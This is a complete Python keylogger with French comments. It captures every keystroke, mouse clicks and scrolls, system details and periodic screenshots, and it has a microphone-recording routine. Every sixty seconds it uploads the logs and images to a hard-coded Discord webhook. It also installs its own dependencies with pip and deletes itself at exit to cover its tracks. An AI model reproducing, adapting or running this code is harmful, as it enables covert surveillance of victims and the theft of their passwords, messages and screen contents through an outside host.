try:
    import logging
    import os
    import platform
    # import smtplib # Non nécessaire pour Discord
    import socket
    import threading
    import wave
    import pyscreenshot
    import sounddevice as sd
    from pynput import keyboard
    from pynput.keyboard import Listener
    # from email import encoders # Non nécessaire pour Discord
    # from email.mime.base import MIMEBase # Non nécessaire pour Discord
    # from email.mime.multipart import MIMEMultipart # Non nécessaire pour Discord
    # from email.mime.text import MIMEText # Non nécessaire pour Discord
    import glob
    import re
    # NOUVELLE IMPORTATION
    import time # Pour la temporisation des captures d'écran
    
    # Nouvelle importation nécessaire pour les requêtes HTTP Discord
    import requests 
    from datetime import datetime
except ModuleNotFoundError:
    from subprocess import call
    # Ajout de 'requests' pour le webhook, les autres sont pour le keylogger
    modules = ["pyscreenshot","sounddevice","pynput","requests"]
    call("pip install " + ' '.join(modules), shell=True)


finally:
    
    # NOUVELLE URL DE WEBHOOK DISCORD
    DISCORD_WEBHOOK_URL = "https://discord.com/api/webhooks/1406189857738588160/4wwXnEAl-qeIkWefMcG5ZgHQG3YP7jzQDaL5am1Mee10RU5e1g-CF4LVFyIJRE39kqIP"
    
    # PARAMÈTRES DE RAPPORT ET DE CAPTURE
    SEND_REPORT_EVERY = 60 # secondes
    SCREENSHOT_PER_REPORT = 3 # Augmenté à 3 pour une meilleure démonstration de la temporisation
    
    # Définition des symboles de touches pour la logique de nettoyage
    BACKSPACE_SYMBOL = '⌫'
    DELETE_SYMBOL = '⌦'
    ENTER_SYMBOL = ' ↵ '

    class KeyLogger:
        def __init__(self, time_interval, screenshot_count):
            self.interval = time_interval
            self.log = "Machine Started..."
            self.screenshot_count = screenshot_count
            self.last_special_key = None
            self.special_key_count = 0
            
            # Dictionnaire pour mapper les noms de touches de pynput à des symboles
            self.special_key_map = {
                'enter': ENTER_SYMBOL, 
                'space': ' ',           
                'tab': '↹',             
                'backspace': BACKSPACE_SYMBOL, 
                'delete': DELETE_SYMBOL,   
                'shift': '⇧',           
                'shift_l': '⇧',         
                'shift_r': '⇧',         
                'ctrl': '⌃',            
                'ctrl_l': '⌃',          
                'ctrl_r': '⌃',          
                'alt': '⌥',             
                'alt_l': '⌥',           
                'alt_r': '⌥',           
                'up': '↑',              
                'down': '↓',            
                'left': '←',            
                'right': '→',           
                'esc': '⎋',             
                'caps_lock': '⇪',       
                'cmd': '⌘',             
                'home': '↖',
                'end': '↘',
                'page_up': 'Page↑',
                'page_down': 'Page↓',
            }


        def appendlog(self, string):
            self.log = self.log + string

        def on_move(self, x, y):
            pass 

        def on_click(self, x, y):
            self.appendlog(f" [🖱️ Click at {x},{y}] ")
            self._flush_special_key()

        def on_scroll(self, x, y):
            self.appendlog(f" [⚙️ Scroll at {x},{y}] ")
            self._flush_special_key()


        def save_data(self, key):
            try:
                # C'est un caractère normal (lettre, chiffre, ponctuation simple)
                current_key = str(key.char)
                
                if self.last_special_key and self.special_key_count > 0:
                    self._flush_special_key()
                
                if current_key:
                    self.appendlog(current_key)

            except AttributeError:
                # C'est une touche spéciale
                key_name = str(key).replace('Key.', '') 

                # Cas spécial pour la barre d'espace
                if key == key.space:
                    key_name = self.special_key_map.get('space', ' ')
                    if self.last_special_key and self.special_key_count > 0:
                        self._flush_special_key()
                    self.appendlog(key_name)
                    return

                # --- Logique de compression des touches spéciales ---
                if key_name == self.last_special_key:
                    self.special_key_count += 1
                else:
                    if self.last_special_key and self.special_key_count > 0:
                        self._flush_special_key()
                    
                    self.last_special_key = key_name
                    self.special_key_count = 1


        def _flush_special_key(self):
            if self.special_key_count > 0 and self.last_special_key:
                key_name_pynput = self.last_special_key
                display_symbol = self.special_key_map.get(key_name_pynput, key_name_pynput)
                
                # Formatage selon la règle : '⇧' ou '⇧(x3)'
                if self.special_key_count > 1:
                    log_entry = f" [{display_symbol}(x{self.special_key_count})] "
                else:
                    # Ajoute un espace avant pour s'assurer que les blocs sont séparés
                    log_entry = f" [{display_symbol}] "
                    
                self.appendlog(log_entry)
                
                self.last_special_key = None
                self.special_key_count = 0

        # MÉTHODE CORRIGÉE : Traite le log brut pour obtenir le texte final
        def _process_final_log(self, log_data):
            # ... (Logique de _process_final_log inchangée, pour la clarté, elle n'est pas répétée ici) ...
            
            final_text_lines = [""] 
            log_data = re.sub(r'Machine Started...', '', log_data)
            log_data = re.sub(r'\n--- System Info ---\n.*?\n-------------------\n', '', log_data, flags=re.DOTALL)
            log_data = re.sub(r' \[.*?\] ', ' ', log_data)
            strokes = re.split(r'(\[.*?\])', log_data)
            BACKSPACE_SYMBOL = self.special_key_map.get('backspace', '⌫')
            ENTER_SYMBOL_RAW = self.special_key_map.get('enter', ' ↵ ').strip()
            
            for stroke in strokes:
                if not stroke:
                    continue

                current_line_index = len(final_text_lines) - 1
                
                match_special = re.match(r'^\[(.*?)\]$', stroke.strip()) 
                
                if match_special:
                    content = match_special.group(1).strip()
                    match_mult = re.match(r'(.*)\(x(\d+)\)', content)
                    if match_mult:
                        symbol = match_mult.group(1).strip()
                        count = int(match_mult.group(2))
                    else:
                        symbol = content
                        count = 1
                        
                    if symbol not in (BACKSPACE_SYMBOL, ENTER_SYMBOL_RAW):
                        continue

                    for _ in range(count):
                        if symbol == BACKSPACE_SYMBOL:
                            if final_text_lines[current_line_index]:
                                final_text_lines[current_line_index] = final_text_lines[current_line_index][:-1]
                        
                        elif symbol == ENTER_SYMBOL_RAW:
                            final_text_lines.append("")
                            current_line_index += 1
                
                else:
                    clean_text = re.sub(r'[^\x20-\x7E\s]', '', stroke) 
                    final_text_lines[current_line_index] += clean_text
                        
            return '\n'.join(line for line in final_text_lines).strip()


        def send_discord_file(self, content, file_paths):
            temp_report_filename = f"keylog_report_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
            all_files = {} # Dictionnaire pour stocker tous les fichiers (rapport et captures)
            
            # Liste pour stocker tous les noms de fichiers créés pour les nettoyer à la fin
            files_to_clean = [temp_report_filename] + file_paths
            
            try:
                # 1. Écrire le contenu du rapport dans un fichier temporaire
                with open(temp_report_filename, 'w', encoding='utf-8') as f:
                    f.write(content)
                
                # 2. Ouvrir tous les fichiers
                for i, path in enumerate([temp_report_filename] + file_paths):
                    file_descriptor = open(path, 'rb') 
                    all_files[f'file{i+1}'] = (os.path.basename(path), file_descriptor)

                
                # Le contenu du message (le texte qui accompagne les fichiers)
                payload = {
                    "content": f"**Nouveau rapport**\nHorodatage : `{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}`\nFichiers joints : `{len(file_paths)}` captures, `1` rapport."
                }

                # Envoi de la requête POST au webhook Discord
                response = requests.post(DISCORD_WEBHOOK_URL, data=payload, files=all_files) 
                
                # Vérifier la réponse
                if response.status_code == 200 or response.status_code == 204:
                    print(f"Rapport (et captures) envoyé avec succès à Discord. Code: {response.status_code}")
                    return True
                else:
                    print(f"Erreur lors de l'envoi à Discord. Code: {response.status_code}, Réponse: {response.text}")
                    return False

            except Exception as e:
                print(f"Erreur lors de l'envoi du rapport Discord: {e}")
                return False
            
            finally:
                # 3. S'assurer que TOUS les descripteurs de fichiers sont fermés
                for name, (filename, fd) in all_files.items():
                    try:
                        fd.close()
                    except:
                        pass
                        
                # 4. S'assurer que TOUS les fichiers temporaires sont supprimés
                for filename in files_to_clean:
                    if os.path.exists(filename):
                        try:
                            os.remove(filename)
                        except Exception as e:
                            print(f"Erreur lors de la suppression de {filename}: {e}")
                

        def report(self):
            self._flush_special_key()
            
            # 1. Traitement du log
            final_text = self._process_final_log(self.log)
            report_content = f"""
================================
     JOURNAL DES FRAPPES BRUT
================================
{self.log}


================================
       TEXTE FINAL RECONSTRUIT
(Corrections et Retour Arrière Appliqués)
================================
{final_text}
"""
            
            # 2. Capture des écrans avec temporisation
            captured_files = []
            
            # Calcul de l'intervalle de temps entre les captures
            # On divise l'intervalle total par le nombre de captures (ou 1 si 0 ou 1)
            num_captures = max(1, self.screenshot_count)
            # Pour étaler sur SEND_REPORT_EVERY, il y a (num_captures - 1) intervalles de temps
            # Ex: 3 captures => 2 intervalles. 60s / 2 = 30s d'attente.
            # Cependant, si on veut que la dernière capture soit prise juste avant l'envoi du rapport,
            # on prend l'intervalle entre les captures.
            
            # Temps total disponible pour les captures (légèrement moins pour le traitement)
            # Simplification: on prend l'intervalle total et on le divise par le nombre de "slots"
            # Si 3 captures, on a 3 slots (0s, 30s, 60s). Pour 3 captures sur 60s, l'intervalle est 60/3 = 20s
            # on prend à 0s, 20s, 40s.
            
            # Si on veut N captures uniformément réparties, l'intervalle est:
            if num_captures > 1:
                delay = self.interval / num_captures
            else:
                delay = 0 # Aucune attente si une seule capture

            print(f"Préparation des captures: {num_captures} captures, intervalle de {delay:.2f} secondes.")
            
            for i in range(self.screenshot_count):
                # Si ce n'est pas la première capture, attendre l'intervalle calculé
                if i > 0 and self.screenshot_count > 1:
                    time.sleep(delay)
                    
                # Prendre la capture
                filename = f"screenshot_{datetime.now().strftime('%Y%m%d_%H%M%S')}_{i+1}.png"
                try:
                    self.screenshot(filename)
                    captured_files.append(filename)
                    print(f"Capture {i+1}/{self.screenshot_count} prise après {i * delay:.2f}s.")
                except Exception as e:
                    print(f"Erreur de capture d'écran: {e}")
                    
            # 3. Envoi sur Discord
            self.send_discord_file(report_content, captured_files)
            
            self.log = "Machine Started..." 
            timer = threading.Timer(self.interval, self.report)
            timer.start()

        def system_information(self):
            # ... (méthode inchangée) ...
            hostname = socket.gethostname()
            ip = socket.gethostbyname(hostname)
            plat = platform.processor()
            system = platform.system()
            machine = platform.machine()
            self.appendlog(f"\n--- System Info ---\n")
            self.appendlog(f"Hostname: {hostname}\n")
            self.appendlog(f"IP: {ip}\n")
            self.appendlog(f"Processor: {plat}\n")
            self.appendlog(f"OS: {system}\n")
            self.appendlog(f"Architecture: {machine}\n")
            self.appendlog(f"-------------------\n")

        # NOTE: Les méthodes microphone est inchangée
        def microphone(self):
            fs = 44100
            seconds = SEND_REPORT_EVERY
            
            filename = 'audio_capture.wav'
            recording = sd.rec(int(seconds * fs), samplerate=fs, channels=2)
            sd.wait() 
            
            with wave.open(filename, 'wb') as wf:
                wf.setnchannels(2)
                wf.setsampwidth(sd.default.samplerate)
                wf.setframerate(fs)
                wf.writeframes(recording.tobytes())
            
            self.appendlog(f" [🎤 Audio enregistré : {filename}] ")


        def screenshot(self, filename):
            img = pyscreenshot.grab()
            img.save(filename)
            
            self.appendlog(f" [📸 Capture d'écran : {filename}] ")


        def run(self):
            self.system_information() 
            keyboard_listener = keyboard.Listener(on_press=self.save_data)
            
            report_thread = threading.Thread(target=self.report)
            report_thread.daemon = True 
            report_thread.start()
            
            with keyboard_listener:
                keyboard_listener.join()
            
            if os.name == "nt":
                try:
                    pwd = os.path.abspath(os.getcwd())
                    os.system("cd " + pwd)
                    os.system("TASKKILL /F /IM " + os.path.basename(__file__))
                    print('File was closed.')
                    os.system("DEL " + os.path.basename(__file__))
                except OSError:
                    print('File is close.')

            else:
                try:
                    pwd = os.path.abspath(os.getcwd())
                    os.system("cd " + pwd)
                    os.system('pkill leafpad')
                    os.system("chattr -i " +  os.path.basename(__file__))
                    print('File was closed.')
                    os.system("rm -rf" + os.path.basename(__file__))
                except OSError:
                    print('File is close.')

    # Instanciation mise à jour
    keylogger = KeyLogger(SEND_REPORT_EVERY, SCREENSHOT_PER_REPORT)
    keylogger.run()